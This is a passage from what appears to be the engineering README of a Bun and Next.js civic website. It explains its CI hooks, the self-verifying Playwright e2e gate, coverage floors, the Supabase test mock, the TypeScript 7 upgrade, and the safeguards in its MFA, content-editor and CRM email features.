The rule reads the local bin set out of `node_modules/.bin`, so a dependency that arrives tomorrow is covered without the guard being edited. CI runs it over the **whole tree** with `--all`, not just the staged subset, so a violation that arrived by a merge is caught too), the test-environment guard (`scripts/hooks/vitest-environment.mjs` — **every** test file must declare its Vitest environment on its first line, because Vitest constructs an environment per file and jsdom's construction was 63% of the unit suite's time; the guard also requires the `node` environment on any test that reaches for `Bun.*`, directly or through an imported script, because Vitest's `jsdom` environment replaces the worker's global with the jsdom window's and the `Bun` global does not survive that swap on every platform), and `playwright test --list` when `e2e/**` changes (spec parse only — no browser launch).
- **`lefthook.yml` is 759 lines of wiring; the logic is in `scripts/hooks/*.mjs`.** Every
  guard that was a `run: |` bash block is now a `bun scripts/hooks/<name>.mjs` call, and
  its rationale comment moved into that file's header — where it sits beside the code it
  explains rather than four hundred lines above it. `lefthook.yml` keeps what only it can
  know: the `glob` that decides when a guard runs, its `priority`, and the staged-file
  arguments. The number above is re-derived from the file on every commit, so it cannot
  drift silently. Two things stayed inline deliberately: the `suppress-count` gate, because
  its `BASELINE=12` is what `check-doc-claims.mjs` parses, and the eight guards that were
  already one-line `bun scripts/check-*.mjs` calls. **Adding a guard means adding a file
  under `scripts/hooks/`, not writing bash in YAML.**
- **pre-push**: lint → unit → typecheck → production build → peer-deps → **Playwright e2e delivery gate** (full suite, `workers=1`) when the push range touches `src/`, `e2e/`, `public/`, `supabase/`, app configs, or the lockfile. Docs-only pushes skip e2e with an explicit note.

### The e2e gate is self-contained — and it proves it tests this build

`reuseExistingServer` used to mean a local run adopted whatever was already
listening on the port. That is a reasonable convenience, and it is also how
the suite came to drive **the wrong application** without saying so.

**It happened here.** Another Next.js app on the same machine was listening on
the e2e port; Playwright reused it; the suite drove it; and the first thing
that failed was `waiting for locator('#auth-tab-password')` — an element the
*other* application does not have. The error named a locator and said nothing
about the fact that the entire suite was pointed at a different product.
Ninety-four tests "did not run", and the report read like a product
regression.

The page snapshot gave it away: the other app's name, in the header.

Four things now prevent it, and none of them require the caller to supply a
placeholder environment or a port:

| Change | What it does |
|---|---|
| `scripts/build.mjs` | **Makes the e2e build self-contained.** With `NEXT_E2E_BUILD=true` it loads `.env.local` when present, fills only genuinely absent public values with loopback placeholders, and writes the selected app port to `.next/e2e-port`. A fresh checkout builds without a real Supabase project. |
| `e2e/helpers/ports.ts` | **One source of truth for the ports, chosen rather than hard-coded.** It probes for a free adjacent app/mock pair, honors an explicit `E2E_PORT`, and reuses the port recorded by the build. No custom port is needed to avoid a busy 3100. |
| `playwright.config.ts` | **Never reuses a server, and supplies the runtime fallbacks.** It starts `next start` from `.next` on the chosen port with `reuseExistingServer: false`; if `.env.local` is absent it gives the server the same loopback placeholders the build used, including a marker that keeps live-only specs skipped. |
| `e2e/global-setup.ts` | **Proves the server under test is this build.** Next writes the build id into the RSC flight payload as the segment's `b` field, so one marker answers both questions that matter: *which* application is answering, and *which* build of it. A stale server fails the same way a foreign one does. |

The gate **starts its own server on a port it verified is free**; the global
setup is the second guard, not the mechanism that avoids the collision. A
remaining mismatch means a stale or foreign process won the race for the
port, and the failure names that cause instead of reporting a locator in the
wrong product.

**One subtlety worth keeping:** the build id is read from the flight
payload's `b` field, not by searching the page for the id as a substring. A
page that merely *mentions* the id would satisfy a bare search, and this is a
check about the server's identity. The payload's quotes arrive escaped
(`\"b\":\"<id>\"`) because it is embedded in a `<script>` as a JSON string, so
the escaping is undone first.

**And a dead guard, found on the way.** The commit-time spec-parse hook's
glob was `e2e/**/*.spec.ts`. lefthook matches with gobwas/glob, where `**/`
means *one or more directory levels* — so that pattern does **not** match
`e2e/contact.spec.ts`. Every spec in this repository sits directly in
`e2e/`, so **the glob matched nothing and the hook had been dead since it
was written**: a guard that reported success while measuring nothing.
Verified with lefthook's own matcher:

```
$ lefthook run pre-commit --file e2e/contact.spec.ts
│  old (skip) no matching staged files
```

It is now two globs — `e2e/*.{ts,tsx}` for the files directly in `e2e/` and
`e2e/**/*.{ts,tsx}` for the ones below it — because `**/` cannot express
"zero or more levels" on its own. The scope is the whole `e2e/` TypeScript
rather than just the specs, because `e2e/helpers/ports.ts` is imported by the
specs and a syntax error in it is a spec that cannot be listed.
`e2e/global-setup.ts` is the exception: Playwright does not load the global
setup at `--list` time, so that file is covered by the type check instead
(`tsconfig.json`'s `include` is `**/*.ts`).

- **The coverage gate is per-file, not a global percentage, and that is deliberate.**
  Vitest's bare `statements: 90` is checked against the *aggregate* over every included
  file, so a stricter file cannot raise it and a looser one silently lowers it for
  everything else. `vitest.config.mts` therefore names globs: 90 across the board, with
  `src/lib/actions/crm.ts` on an explicit floor of **89 / 85 / 100 / 93** and
  `src/lib/actions/content.ts` on **96 / 88 / 100 / 100** (raised 2026-11-29 with the
  hidden-count, copy-region, status-audit and rename gaps; was **65 / 57 / 70 / 70**). Both were in **no threshold
  at all** until recently — neither was in the `include` list — which is how a
  ceiling refusal stayed dead code and a `created_by` column stayed unwritten with
  the pipeline green. Their remaining uncovered branches are `?? 0` / `?? 'draft'`
  defences against `NOT NULL` columns. A floor is a ratchet, not an exemption: it can
  only go up.
- **The coverage measurement depends on the Bun version, and the floors have
  to rest on tests rather than on the instrument.**
  Bun's v8 coverage changed how it counts a **never-taken fallback**: the
  older canary counted `value ?? fallback` as covered when only the left
  side was taken, and the newer canary counts it as uncovered. Measured on
  the same tree, the same tests:

  | | Bun `6bb5dc195` | Bun `9b4284f7` |
  |---|---|---|
  | `crm.ts` branches | 93.07% | **84.91%** |
  | the thresholded set | 92% | 87% |

  The newer numbers are the *accurate* ones: a fallback nobody exercises is
  not coverage. And the floors had been satisfied partly by the old
  instrument's over-reporting — so the gate had been failing on CI since the
  canary moved, masked by the `Bun is not defined` failure that the
  `--bun` fix removed. It surfaced as
  `Coverage for branches (84.91%) does not meet "src/lib/actions/crm.ts"
  threshold (85%)`.

  The response was to **test the gap, not to lower the floor**. The
  fallbacks that a caller can actually reach — the media library's defaults
  for a row with no metadata, the directory query with no filter, the
  health probe answering with a body it does not recognise, a file whose name
  reduces to nothing — are now exercised by new tests. `crm.ts` went from
  84.91% to **86%** and the floors are unchanged.

  What is left uncovered in `crm.ts` is mostly **error paths** — `if (error)
  return { success: false, error: error.message }` and its neighbours — and
  those are a real gap the floor deliberately allows at 85%, not something to
  annotate away. `/* v8 ignore next */` is available for a branch that is
  genuinely unreachable, and it makes the measurement identical under both
  Buns — but it also removes the branch from the denominator, so it is a
  statement about the code rather than a way to make a number.

  The rule this leaves behind is the one the repository already applied to
  `tsrs`: **a gate's output must not depend on a moving toolchain**, and
  when it does move, the gap is a gap in the *tests*. `/* v8 ignore next */`
  is available for a branch that is genuinely unreachable, and it makes the
  measurement identical under both Buns — but it also removes the branch
  from the denominator, so it is a statement about the code rather than a
  way to make a number.
- **Two exclusion globs do not compose; write one.** Vitest treats each threshold key
  as its own "everything except this" set, so naming `'!crm.ts'` and
  `'!content.ts'` separately makes each one *include* the other file, and each set
  then fails on the other's floor. The exclusion has to be a single
  `'!src/lib/actions/{crm,content}.ts'`.
- **Adding a file to `include` can turn the gate red without touching anything else.**
  The same aggregate arithmetic is why. `src/lib/image-size.ts` entered at 86% branches
  and pulled everything-except-`crm.ts` from 90.0% to 89.86% — the build failed on
  coverage alone, with 895 tests green. The fix is to cover the new file, never to
  widen an exclusion to accommodate it: the whole point of naming globs is that a
  file in the list is a file being measured.
- **A gate that is sometimes red is not a gate.** The `blocks.test.ts` property
  suite (four properties × 300 generated documents, up to three serialize → parse →
  sanitize cycles each) sat right at Vitest's 5s default once `v8` instrumentation
  was on, and failed *intermittently* under `test:coverage` — pass or fail depending
  on machine load. That trains people to re-run until green, which is how a real
  regression gets through. The budget is now stated per suite
  (`PROPERTY_TIMEOUT_MS`) with the run count and every assertion untouched; raising
  `testTimeout` globally would have hidden the same cost everywhere else.
- **A mock narrower than the real client fails on correct code.** Five suites
  hand-rolled their own `adminClient`, each modelling the smallest slice it needed.
  `saveContent` legitimately calls `.update().eq().select().maybeSingle()` — the
  shape PostgREST requires to report whether an UPDATE matched a row at all — while
  `content-revisions`' `update()` returned `{ eq: () => Promise.resolve(...) }`, so
  correct code failed a green suite. `src/lib/__tests__/supabase-mock.ts` is the
  shared row-based replacement, and **all eight action suites now use it**: the
  three CRM suites were converted, so nothing asserts on call *arguments* any
  more. The conversion was worth its cost immediately — it found four places
  where the shared mock was wrong rather than merely narrow:

  - `.in()` and `.neq()` matched a **null** row. PostgREST's `in.(null,…)` still
    matches the non-null entries but never the null one, and `s <> 'active'` is
    UNKNOWN rather than true when `s` is null. Both are now excluded, and
    `supabase-mock.test.ts` pins it.
  - A **chunked insert** answered with a single row. PostgREST returns an array
    from an insert with `RETURNING`, so the CSV importer's `(created || []).map(…)`
    hit `map is not a function` on a correct caller.
  - A **`DELETE … RETURNING`** answered `data: null` unconditionally. supabase-js
    sends `Prefer: return=representation` for `.delete().select(…)`, and
    `deleteCRMTask` depends on the deleted row, so the action reported failure
    for a delete that had worked.
  - The builder was **not a `PromiseLike`**, so a test could not `await` one
    without a cast.

  The mock still deliberately does **not** model `.or()`, `.contains()` or
  `.textSearch()`: those are PostgREST query-string languages, and reproducing
  them means reimplementing PostgREST's parser. A test reaching one must declare
  `filterRows` — the rows that filter actually selects — and reaching one without
  declaring it returns **no rows**, so the omission fails loudly instead of
  passing. The handful of tests about a filter *string's contents*
  (search-term sanitisation) record the arguments via `{ recordFilters: true }`
  alongside the rows, because a string that would produce a 400 satisfies every
  assertion about rows.

  **One thing a row-based mock cannot show is pinned explicitly.** Deleting the
  `.order('id', …)` from `resolveBroadcastRecipients` — the fix for a contact
  being mailed twice across a page boundary — fails nothing about rows, because
  the resolved audience never leaves the resolver and a count is identical either
  way. `crm.test.ts` asserts it through `orderCalls` for that reason. Mutating
  the source to delete that `.order()` fails that test and no other in the file,
  which is the evidence it is doing the job no row assertion could.
- Bypasses (documented in `lefthook.yml`): `LEFTHOOK=0`, `LEFTHOOK_EXCLUDE=<command>`.

---

## Deferred Upgrades

### TypeScript 7 — DONE, and it needed Next.js 16.4

It was blocked for a year, and the block was real: Next.js 16.3 loads
TypeScript through the JS compiler API (`lib/typescript.js`), and TypeScript 7
removed that file — TS 7 is the native (Go) compiler and ships a `tsc`
**binary**, not an API. Tracking: [vercel/next.js#95633](https://github.com/vercel/next.js/issues/95633).

**Next.js 16.4 enabled the shim architecture.** It ships `experimental.useTypeScriptCli`,
which runs the `tsc` binary instead of the API, resolving that binary from
the `typescript` package's `bin` metadata. Through `tools/typescript-shim/`,
this `tsc` binary delegates directly to native `tsrs` (the Rust port of TypeScript 7)
while answering `--showConfig` locally. `next.config.ts` sets it, with the
reasoning inline.

The spawn uses `process.execPath`, which under `bun --bun next build` is the bun
binary. So the type check that runs inside the build runs on **Bun** through
`tsrs`, in a project with no Node.js and no secondary compiler.

**The `tsconfig.json` needed no changes.** It was already shaped for TS 7
(`moduleResolution: bundler`), and the build does not rewrite it —
verified by diffing before and after a full build.

**The project exclusively runs `tsrs` for TypeScript 7.** `tsrs` (the native
Rust compiler port) is the sole type-check gate in CI, pre-commit, and the
Next.js build shim. See "The runtime is Bun" for the details.

**TypeScript 6 was never worth having** — a bridge release of deprecations
only — and it is now moot.

---

## Known Follow-ups

Deliberately left undone. None block the apex cutover.

1. **The dark civic pages keep their gradient stops.** ~690 raw palette classes
   were swept to tokens and verified pixel-identical (`scripts/token-sweep.mjs`).
   What remains are the atmospheric `from-`/`via-`/`to-` gradient stops and a
   handful of `indigo-*`/`emerald-*` status tints, which have no token equivalent.
   Collapsing them would flatten a deliberate design choice, so they stay.
2. **Apex SPF does not authorise Resend.** Application mail passes DMARC on
   Resend DKIM alignment alone. `_spf.resend.com` is NXDOMAIN, so adding that
   `include` would make the whole record a `permerror`. Resolving this is a
   decision, not a mechanical fix — see the recovery log §8.
3. ~~**`google._domainkey` is unpublished**~~ — **resolved (2026-11).** The record is published (verified 2026-11-03) and aggregate reports confirm DKIM PASS for Workspace outbound mail. See [the recovery log](./docs/infrastructure-and-email-recovery-log.md) §9.
4. **Shipping rates are placeholders** inherited from the previous site's New
   Zealand tariff. See `src/config/commerce.ts`.
5. **HSTS `preload` + `includeSubDomains`** pins every subdomain to HTTPS for
   ~12 months once submitted, including staging.
6. **Existing CRM tags are not lowercased.** Every write boundary now
   normalises — contact schema, segment schema, broadcast audiences, merge,
   and the filter parser all run through `normalizeTags` — but rows written
   before that fix still hold `Choir` next to `choir`. The remainder is the
   one-time `UPDATE … lower(tags)`, a data change that belongs to the chapter,
   not to a deploy.
7. **The admin surfaces have seeded browser coverage.** One MFA-enrolled admin
   fixture drives the setup project, `e2e/admin-authenticated.spec.ts` and
   `e2e/mfa-challenge.spec.ts`; a non-MFA admin is no longer usable because the
   admin gate requires AAL2. The setup signs in, answers the TOTP challenge, and
   stores the AAL2 session. The admin suite now also drives the content editor's
   link flows in a real browser: add, edit in place, remove, collapsed-caret
   insertion, the in-page-target refusal and the cross-block refusal. The three
   `E2E_ADMIN_*` secrets (email, password, base32 TOTP seed) are declared in
   `scripts/ci-env.mjs` and registered in `scripts/secrets-registry.mjs`; the TOTP
   seed is read by `e2e/helpers/admin-auth.ts` inside the e2e build or CI, and by
   the local seed script to step up before rotating the factor. The configured
   project is not necessarily isolated — staging and production share one here.
   The one remaining skip in that suite is the CRM create/edit/delete test, which
   writes a real row and is gated on `E2E_ALLOW_DB_WRITES=1`; a skipped suite must
   never be read as a passing one.
8. **Pre-existing CMS images still carry no `width` / `height`.** New and edited
    images are measured from their bytes at upload, and a hand-typed URL is
    measured client-side, so nothing added from here on shifts. The content
    migrated from Google Sites does not: those images sit on external hosts that
    are largely dead, so a backfill would rewrite every `content` row — and mint
    a revision per row — for what would mostly be no-op measurements. It is also
    a production data change, which belongs to the chapter rather than to a
    deploy. Cheaper when an author touches the page anyway.
9. **The edge `checkout` function is now rate-limited.** It shares the
    `search_rate_limit` rolling-window table with the search and WALL-E
    functions under a `checkout:` ip prefix, 10/min/IP — the same limit the
    Next route carries. `verify_jwt` still accepts the publishable key (public
    by construction), so the CORS `origin` restriction remains inert for a
    non-browser client; the table-backed window is the working control. Rows
    older than 7 days are purged nightly by pg_cron (migration
    20261008000000 — the edge functions insert and count but never delete).
10. **Consent is filterable, countable, saveable, and captured — but the reason is
    not recorded, and pre-existing rows are not backfilled.** `getCRMContacts` takes
    `consent: 'opted_out' | 'opted_in' | 'unasked'`, the dispatch bar names how many
    matching contacts were excluded rather than asserting that exclusion happens, and
    `crm_segments.consent` (migration 20261005000000) means the audit can be saved as
    a reusable segment. Migration `20261005020000` makes the column nullable and the
    contact form carries a second checkbox, so "never asked" is now a state the
    database can hold and a person who asked a question is no longer implicitly on
    the mailing list. The two numbers reconcile deliberately: `count + excludedCount`
    is every contact the audience rules matched, because both come from one target
    specification rather than two.

    Two things this deliberately did **not** do, and they are chapter decisions
    rather than deploys. **Why** somebody declined is still unrecorded — a volunteer
    answering "why did I stop hearing from you?" has nothing to read, and the answer
    lives only in an email thread. And **existing rows keep their `false`**, so a
    historical `false` still reads as `opted_in` when it may never have been an
    agreement at all; nothing here converts it into one. Until the chapter decides
    otherwise, use the `unasked` filter to find the genuinely unasked contacts and
    treat pre-migration `false` values as unknown-but-reachable. See
    `docs/crm-operations.md`.
11. **The next campaign reaches fewer people than the last one, and that is
    correct.** Migration `20261005020000` drops the `do_not_email` default, so every
    contact created by a path that does not ask — profile signup, store order, a CSV
    import with no consent column — is `NULL` ("never asked") and therefore excluded,
    where previously the column default opted them in. Enforcement was never the
    problem; capture was. A chapter-visible number changes on deploy, which is worth
    knowing before the first campaign goes out rather than after.
12. **`crm_sync_historical_records()` and the three `fn_sync_*_to_crm()` triggers
    were the only privileged functions not pinned to `search_path = ''`.** All three
    triggers fired on rows reachable from the public internet — the contact form's
    RPC is `SECURITY DEFINER` and granted to `anon`, and the trigger fires on
    its owner-privileged insert, with `RLS` bypassed and a `search_path` starting
    at `public`. (An earlier draft of this note named a `WITH CHECK (true)` INSERT
    policy for `anon`; that policy was dropped at 20260922050000 and never
    recreated. The conclusion — pin the path — was right; the stated mechanism
    was stale.) The pre-commit guard only checked that *a* `SET search_path` was
    present, and `= public` satisfies that; it now checks the value and the
    body's qualification. Fixed by migration 20261005010000, which re-declares
    the three. Note: `fn_sync_contact_submission_to_crm()` is declared in
    20261005020000 instead, because that version also writes `do_not_email`;
    leaving it in 20261005010000 would have produced a dead intermediate
    declaration on a partial apply.
13. **The merge RPC's arithmetic is plpgsql and only a text test covers it.**
    `merge_crm_contacts` is `SECURITY DEFINER`, `search_path = ''`,
    `service_role`-only, and locks both rows survivor-first. No row-based mock can
    execute it, so `merge-crm-contacts-migration.test.ts` reads the migration and
    asserts the properties — a guard against editing the SQL, which is the
    realistic regression. It does not execute it: `migration-dryrun.mjs` is
    `supabase db push --dry-run`, which diffs the migration history against the
    linked project and never applies a statement.
    So nothing in the repository runs `merge_crm_contacts`, and the first execution is
    the push itself. A test that reads SQL is not a test that runs it, and neither is
    a diff.
---

## Agent Skills

Skills are installed in `.agents/skills/` (symlinked for discovery at `.claude/skills/`).
The vendored ones are pinned in `skills-lock.json` — load on demand, do not load
all skills upfront, do not re-install manually.

Three skills are **not** vendored: `cms-editor-and-crm`,
`self-hosted-runner-ci`, and `ice-crawl-and-evidence`. They are written for this
codebase, are not in the lockfile, and are meant to be edited when an invariant
changes.

Full usage guide with project-specific context for each skill: **[SKILLS.md](./SKILLS.md)**

Quick trigger table:

| Skill | Load when |
|---|---|
| `brainstorming` | New feature or behavior change with open design choices, before code |
| `writing-plans` | Approved spec or requirements for a multi-step change |
| `frontend-design` | New UI or visual redesign |
| `documentation-writer` | New or restructured tutorial, how-to, reference or explanation |
| `security-review` | Security audit, or a change to auth, RLS, uploads, sanitizer or secrets |
| `cms-editor-and-crm` | **Any change to the content editor, the CRM, `sanitize.ts`, or anything that can send email** |
| `ice-crawl-and-evidence` | **ICE crawler, DOJ cursor, `ice_crawl_*` schema, or `ice-evidence` bucket** |
| `self-hosted-runner-ci` | **CI workflows, runner health/setup, e2e build tuning, Playwright concurrency** |
| `vercel-react-best-practices` | Writing or refactoring any React / Next.js code |
| `vercel-composition-patterns` | Component API design, compound components, boolean-prop refactors |
| `web-design-guidelines` | UI or a11y audits |
| `vercel-react-view-transitions` | Page/route animations, shared element morphs |
| `deploy-to-vercel` | Deploying or creating preview deployments |
| `vercel-cli-with-tokens` | Vercel CLI in CI / token-based automation |
| `vercel-optimize` | Vercel cost or performance investigation |
| `writing-guidelines` | Docs or copy review |
| `vgpu` | WebGPU / shader work (`vgpu` package) |
| `vercel-react-native-skills` | Not applicable — web-only project |

Update: `bunx skills update` · Restore: `bunx skills experimental_install`

---

## The admin surfaces

Two admin surfaces own the material a volunteer actually edits. They have their
own docs, because their failure modes are invisible to review and to unit tests.

- **Two-factor authentication** — [`docs/mfa.md`](./docs/mfa.md). Enrolment,
  the step-up contract, and the gates. MFA is mandatory for administrators and
  optional for every other account: admin routes require enrollment when neither
  an authenticator nor email codes are on, the account page auto-enrolls an
  admin with no factor, and the removal action keeps an administrator's last
  second factor. Email codes are an app-owned option for every account, admins
  included. Read it before changing `src/app/auth/mfa/`, `src/lib/mfa-guard.ts`,
  `src/lib/email-mfa*` or `MfaSettings.tsx`. Three things there are load-bearing
  and each has failed visibly:

  - **The challenge page answers TOTP and email**, and filters TOTP on
    `factor_type`. Picking the first verified factor of *any* type made a phone
    factor send an SMS and then reject the digits permanently, with no
    explanation. Email is a separate app-owned challenge, not a phone factor.
  - **A guard failure has a `reason`, and only `step_up_required` earns a redirect.**
    Redirecting on every failure was a four-hop loop — a `listFactors` failure sent
    the user to a page that could not read its factors either, then to `/login`,
    then back to a gated route. `state_unknown` fails closed and is *shown* as a
    fault. Email proof-read errors take the same path.
  - **Recovery has three layers.** A second authenticator survives one lost device;
    email codes survive a lost phone; one-time recovery codes reset a lost TOTP
    factor. Recovery codes are app-owned, stored only as hashes, generated only at
    AAL2, and consumed once. Redemption removes the verified TOTP factors and
    forces re-enrollment; it never becomes an app-level AAL2 cookie. Email MFA has
    its own proof row bound to one Supabase session and must never be audited as
    `aal2` — it uses `mfa_level = 'email'`.

  `/account` and `/auth/mfa` read **live** `listFactors()` and email-MFA status
  rather than AAL alone, because AAL comes from the cookie snapshot and the two
  disagree after 2FA is unenrolled elsewhere — which produced an unanswerable
  challenge. A commit message on that gate named a cause that is unreachable on
  the installed SDK; the comment above the gate now states the real one.

- **Content editor** — [`docs/content-editor.md`](./docs/content-editor.md).
  Block model in `src/lib/blocks/`, shell in `ContentEditor.tsx`, server actions
  in `src/lib/actions/content.ts`. Three invariants matter most: autosave persists
  with the document's *current* publish state (an earlier version hardcoded
  `draft` and quietly unpublished live pages); image deletion checks
  `content.body`, `content.featured_image` **and** `content_revisions.body`
  before removing an object; a revision restore writes the revision's
  `featured_image` back instead of clearing the hero; and the history panel
  shows what a restore would change with an inline confirm, never a native
  dialog. Every destructive action on both surfaces goes through the shared
  `ConfirmAction` component — `window.confirm()` asks a blind question and
  cannot be automated, so the paths behind it went untested. Previews enter
  through `EditorPreview`, fed by the live draft; it resolves a per-type
  renderer under `src/lib/content-types/previews/`. Page, post, action and event
  previews open the dialog and render through the same sanitizer and classes as
  the public page; a bulletin renders its archive card inline. A row action
  names the state it reaches: **View** only when a page is live, never a
  public-URL link for a draft, which resolves to a 200 "Page Not Found" that is
  indistinguishable from a typo. SEO
  meta fields (`meta_title` / `meta_description` in `content.metadata`) win
  over derived values in `generateMetadata`.

  **A save carries the version it was based on.** `saveContent` takes an optional
  `expectedUpdatedAt` and turns it into a precondition on the same UPDATE — two
  organizers on one page used to be last-write-wins with no signal, which is the
  default outcome of the one surface whose purpose is to look after written work.
  Three details are load-bearing and each fails silently without its own test:
  the precondition rides on the UPDATE rather than a SELECT-then-UPDATE (which
  would leave a window in which a colleague's save still lands); the returned
  version is the one the `BEFORE UPDATE` trigger wrote, not a JS timestamp (a
  second clock disagrees, and the author's next autosave conflicts with itself);
  and a null claim uses `.is()`, never `.eq()` (`.eq(col, null)` is
  `col=eq.null` and matches nothing, so the guard would fire against an untouched
  page). The editor keeps it in a ref and adopts it from each save's response,
  and a revision restore adopts the version it re-reads — but undo, redo and
  draft recovery deliberately do not, because they never write the row.
- **A status control has to reach the guard, and a snapshot has to match the
  write.** The Status `<select>` sat next to the Publish button and called
  `setStatus` — local state — for years. `status` is part of the document
  snapshot, so `dirty` flipped and the autosave effect published 2.5 seconds
  later: choosing "Draft" on a live page took it off the site with no
  confirmation and no toast. It could not reach the guarded path because that
  function was a no-argument *toggle*, and a toggle cannot express "the author
  picked Draft" — hence `handleSetStatus(next)`. Separately, `persist` snapshotted
  `fields`, whose `status` predates the write, so a successful publish left
  `dirty` true: the toast said "Published", the indicator contradicted it, and
  autosave rewrote the document 2.5s later, minting a second `content_revisions`
  row per publish. Both are pinned in `ContentEditor.safety.test.tsx`.
- **A rejected promise is not a failed result.** `saveContent` returning
  `{success:false}` was always reported. A *rejection* was not: `handleSave` set
  `saving = false` on the line after the `await`, which a rejection skips, and
  `saving` is what disables the Save button — so one dropped connection left the
  editor permanently unable to save itself, recoverable only by reloading, which
  discards the document. The autosave effect was `void persist().then()` with no
  `.catch()` at all, so it claimed "Saving…" for the rest of the session while
  writing nothing. Both now report, and the message names the three things a
  volunteer can act on: not saved, text still on screen, copy it before reloading.
- **CRM and broadcasting** — [`docs/crm-operations.md`](./docs/crm-operations.md).
  Delivery is off the request path: the action writes a `queued` row and the
  `crm-broadcast-send` Edge Function owns delivery and progress. A self-test
  derives its recipient from the session and **cannot be pointed** at anyone
  else; the narrowing lives in the Edge Function, where recipients are resolved.

  `crm_broadcasts.status` omits nothing, but it once omitted `'queued'` — the
  value the app writes and the sender requires — so **every broadcast failed at
  the insert** and no unit test noticed, because they mock the Supabase client.
  A `CHECK` constraint that disagrees with the code is a trap; when you add a
  state, update the constraint in the same change.

  **Two of its guards were broken, in the direction that looks like safety.**
  `isDeliverableAddress` used a POSIX character class, `[^@[:space:],]`, in a
  **JavaScript** regex. There is no such thing inside `[...]`: it is the literal
  run `[ : s p a c e :]`, so the negated set forbade the letters `s p a c e`
  alongside the separators. `alice@example.com` was rejected — the guard stopped a
  self-test reaching several recipients by refusing to reach *any*. And it lived
  only inside the Edge Function, which no test runner can reach, which is why the
  editor and the CRM are covered and the code deciding who receives email was not.
  It is now in `_shared` and unit-tested, and **anything a
  `crm-broadcast-send` guard must be right about belongs in `_shared` for the same
  reason.** A guard that fails closed on legitimate input is still broken, and one
  nobody can see reads as protection.

  **The audience is paged in a stable order.** Both resolvers called
  `.range(offset, …)` with no `.order()`. Offset paging is coherent only against a
  total order that does not change between statements, and PostgREST emits no
  `order` parameter when none is given — so a contact who opted out, or a CSV
  import that landed, between page 3 and page 4 shifts every later row by one. The
  boundary contact is then **mailed twice** and `recipient_count` is wrong; a
  concurrent insert silently skips someone instead. Both now order by `id`, the
  primary key, so the order is total — a non-unique column would still tie. The
  same file's `getCRMExistingTags` already did this, which is what made it an
  oversight rather than a decision.

  **The directory's filters go through one helper, and the consent filter used to
  be dropped by three of the four paths that build a URL.** `src/lib/crm-filters.ts`
  owns the filter→URL, filter→action-argument and segment→filter mappings. The
  quick pills, the saved-segment chips and **the CSV export** each omitted
  `consent`, so an organiser auditing opt-outs clicked a district and the whole
  opted-out population silently reappeared — and exporting from an "Opted Out of
  Email" view produced a file of *every* contact, which is both wrong and the one
  export a chapter takes off-platform. The export and "save as segment" also read
  uncommitted form state rather than the applied filters, so both could act on a
  set that was never on screen. Each omission is a wrong set of people with no
  error, which is why it is one function and a test per path.

  **Three unbounded reads, and one silently capped.** The contact 360 timeline had
  no `.limit()` at all, so a recipient of one 5,000-recipient broadcast had 5,000
  timeline entries on their profile; it is now capped at 50 with a true count and
  a line saying what is not shown. Campaign history and drafts were `.limit(50)`
  and `.limit(20)` with no pager, so a chapter past fifty campaigns could not see
  its fifty-first and a twenty-first draft was unreachable *and* unremovable. The
  composer's tag chips were `slice(0, 40)` with no indication, so a chapter with
  more than 40 tags had constituents who could not be targeted at all. The
  broadcast template carried the same class of bug as a hardcoded apex
  (`BROADCAST_SITE_URL`) in both copies — a staging build mailed links to a
  host that 302s to Google Sites until the cutover. The origin is now a
  parameter: the Next app passes `NEXT_PUBLIC_SITE_URL`, the sender passes
  `APP_URL`, and the parity test asserts neither copy hardcodes an origin.

  **Every wait in a send is now bounded, and two of them were not.** The dispatch
  fetch, the Resend call per recipient, and each progress poll had no timeout. A
  hung dispatch left the composer's button disabled forever with the row still
  `queued`; a hung Resend call stranded the row at `sending` with
  `dispatched_at` set — the one state that must never be re-dispatched; and a hung
  poll froze the progress loop, because its only exit is a `catch` that a hang never
  reaches. Bounds and reasoning: `docs/crm-operations.md`.

  **`markCRMBroadcastFailed` is one-directional on purpose.** The documented
  recovery for a stranded row was "send a new, narrower broadcast" and then mark
  the old one failed — correct, and previously only reachable by editing the
  database. The action can only move a row to `failed`, never back, and refuses a
  row dispatched in the last fifteen minutes, because cutting short a slow send is
  the one irreversible mistake available here.

  **A GET must never change state on the unsubscribe route.** It did: the
  `do_not_email` write sat *above* the method branch, so `GET` opted the contact
  out and only differed in what it rendered afterwards — while the route's own
  docblock said GET only rendered a confirmation. Corporate mail security products
  fetch every URL in an inbound message (Proofpoint, Barracuda, Microsoft Safe
  Links) and clients prefetch on hover, so any of them turns "the recipient
  clicked unsubscribe" into "the recipient's mail gateway clicked unsubscribe" —
  a silent mass opt-out across a 5,000-recipient list. GET now writes nothing and
  renders a form; POST performs the opt-out, told apart by the *body* (`confirm=1`
  from the browser, empty from an RFC 8058 auto-confirm) rather than by sniffing
  `Accept`, which would silently start returning an empty `204` to a real person
  if a mail client changed a header.

**No test may send email, by two different mechanisms.** The contact form's
notifier is *redirected* in e2e: `playwright.config.ts` points
`CONTACT_FUNCTION_URL` at a local mock, and `notifyUrl()` refuses to fall back
to the live URL in an e2e build, so the call is harmless rather than bypassed —
the suite still exercises the delivery-status UI and its failure branches. The
CRM send paths are *refused in code*: `sendCRMBroadcast`,
`sendCRMBroadcastSelfTest` and `sendCRMDirectEmail` return early when
`isE2EMode()` is true, because they dispatch to a live Edge Function that talks
to Resend and there is no redirect for them. That matters the moment e2e gains a
seeded admin session. Any new send path needs the second mechanism;

**The e2e flags must never reach a production deployment.** `isE2EMode()` requires
both `CONTACT_SUBMISSION_TEST_MODE` and `NEXT_E2E_BUILD`, and Playwright sets
both only on the server process it spawns. If either ever appears in a
production environment variable, that deployment becomes a site where CRM sends
silently fail and the contact form posts to a mock — with no UI signal. The admin layout now renders
a loud amber banner whenever `isE2EMode()` is true, so an accidental e2e build
announces itself to the first admin who loads `/admin` rather than reading as
a broken CRM. The two vars themselves are never a "config knob" anyone should
flip on purpose; they are a property of the test harness.

  A preview stays in the campaign history — hiding it would leave a campaign with
  no visible trace — so every column has to say what happened. Its audience reads
  `Nobody — sent only to you`, never `All Constituents`, because a preview row has
  no filters at all, and rendering it the way a campaign renders tells an
  organizer a blast went out when nobody received anything.
`isE2EMode()` requires **both** `CONTACT_SUBMISSION_TEST_MODE` and
`NEXT_E2E_BUILD`, so CI cannot enable it by accident and an admin cannot
disable real delivery by setting one variable.

---

## Visual Editor Overlay & CRM Panel

### Visual Editor Overlay (`src/components/visual-edit/VisualEditOverlay.tsx`)

A full-featured in-page visual editor mounted globally in `src/app/layout.tsx`. Admins toggle it via the **Editorial Button** (icon-only `PenLine` in header, `EditorialDrawerRow` in mobile drawer).

**Capabilities:**
